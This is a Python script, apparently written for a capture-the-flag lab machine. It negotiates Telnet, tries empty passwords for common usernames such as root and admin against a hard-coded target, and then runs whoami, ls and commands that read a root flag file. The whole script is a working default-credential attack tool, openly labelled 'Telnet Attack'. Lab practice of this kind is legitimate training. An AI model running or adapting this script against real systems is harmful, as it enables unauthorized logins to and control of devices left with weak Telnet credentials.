#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
正确处理Telnet协议
"""

import socket
import time

# Telnet命令
IAC  = bytes([255])  # Interpret As Command
DONT = bytes([254])
DO   = bytes([253])
WONT = bytes([252])
WILL = bytes([251])

def handle_telnet_negotiation(sock):
    """处理Telnet协商"""
    sock.setblocking(False)
    time.sleep(0.5)
    
    try:
        data = sock.recv(4096)
        # 对所有DO/DONT请求回复WONT
        # 对所有WILL/WONT不做响应
        response = b''
        i = 0
        while i < len(data):
            if data[i:i+1] == IAC:
                if i+2 < len(data):
                    cmd = data[i+1:i+2]
                    opt = data[i+2:i+3]
                    if cmd == DO:
                        response += IAC + WONT + opt
                    elif cmd == DONT:
                        response += IAC + WONT + opt
                    i += 3
                else:
                    i += 1
            else:
                i += 1
        
        if response:
            sock.send(response)
        
        sock.setblocking(True)
        return data
    except:
        sock.setblocking(True)
        return b''

def telnet_login(host, port, username, password=""):
    """Telnet登录"""
    print(f"[*] Trying: {username}:{password if password else '(empty)'}")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(15)
        s.connect((host, port))
        
        # 处理Telnet协商
        welcome = handle_telnet_negotiation(s)
        
        # 等待login提示
        time.sleep(1)
        s.setblocking(False)
        try:
            more_data = s.recv(4096)
            welcome += more_data
        except:
            pass
        s.setblocking(True)
        
        welcome_text = welcome.decode('utf-8', errors='ignore')
        print(f"  Welcome: {welcome_text[:100]}")
        
        # 发送用户名
        s.send(username.encode() + b'\r\n')
        time.sleep(1)
        
        # 读取密码提示
        s.setblocking(False)
        try:
            prompt = s.recv(4096)
            prompt_text = prompt.decode('utf-8', errors='ignore')
            print(f"  Prompt: {prompt_text[:80]}")
        except:
            pass
        s.setblocking(True)
        
        # 发送密码
        s.send(password.encode() + b'\r\n')
        time.sleep(2)
        
        # 读取响应
        s.setblocking(False)
        response = b''
        try:
            response = s.recv(8192)
        except:
            pass
        s.setblocking(True)
        
        response_text = response.decode('utf-8', errors='ignore')
        print(f"  Response: {response_text[:150]}")
        
        # 检查成功
        if response_text and ('$' in response_text or '#' in response_text or 'welcome' in response_text.lower()):
            print(f"\n[+] SUCCESS!\n")
            return True, s
        
        s.close()
        return False, None
        
    except Exception as e:
        print(f"  Error: {e}")
        return False, None

def main():
    host = "10.129.98.72"
    port = 23
    
    print("=" * 60)
    print("Telnet Attack with Proper Protocol Handling")
    print("=" * 60)
    print(f"Target: {host}:{port}")
    print()
    
    usernames = ["root", "admin", "user", "guest", "meow", "administrator"]
    
    for username in usernames:
        success, sock = telnet_login(host, port, username, "")
        
        if success:
            print("=" * 60)
            print("Executing Commands")
            print("=" * 60)
            print()
            
            commands = [
                "whoami",
                "id",
                "pwd",
                "ls -la",
                "cat /root/flag.txt",
                "find / -name 'flag.txt' 2>/dev/null"
            ]
            
            for cmd in commands:
                print(f"$ {cmd}")
                sock.send(cmd.encode() + b'\r\n')
                time.sleep(1.5)
                
                sock.setblocking(False)
                try:
                    output = sock.recv(8192).decode('utf-8', errors='ignore')
                    print(output)
                except:
                    print("(no output)")
                sock.setblocking(True)
                print()
            
            sock.close()
            return
        
        print()
    
    print("[-] All attempts failed")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Interrupted")
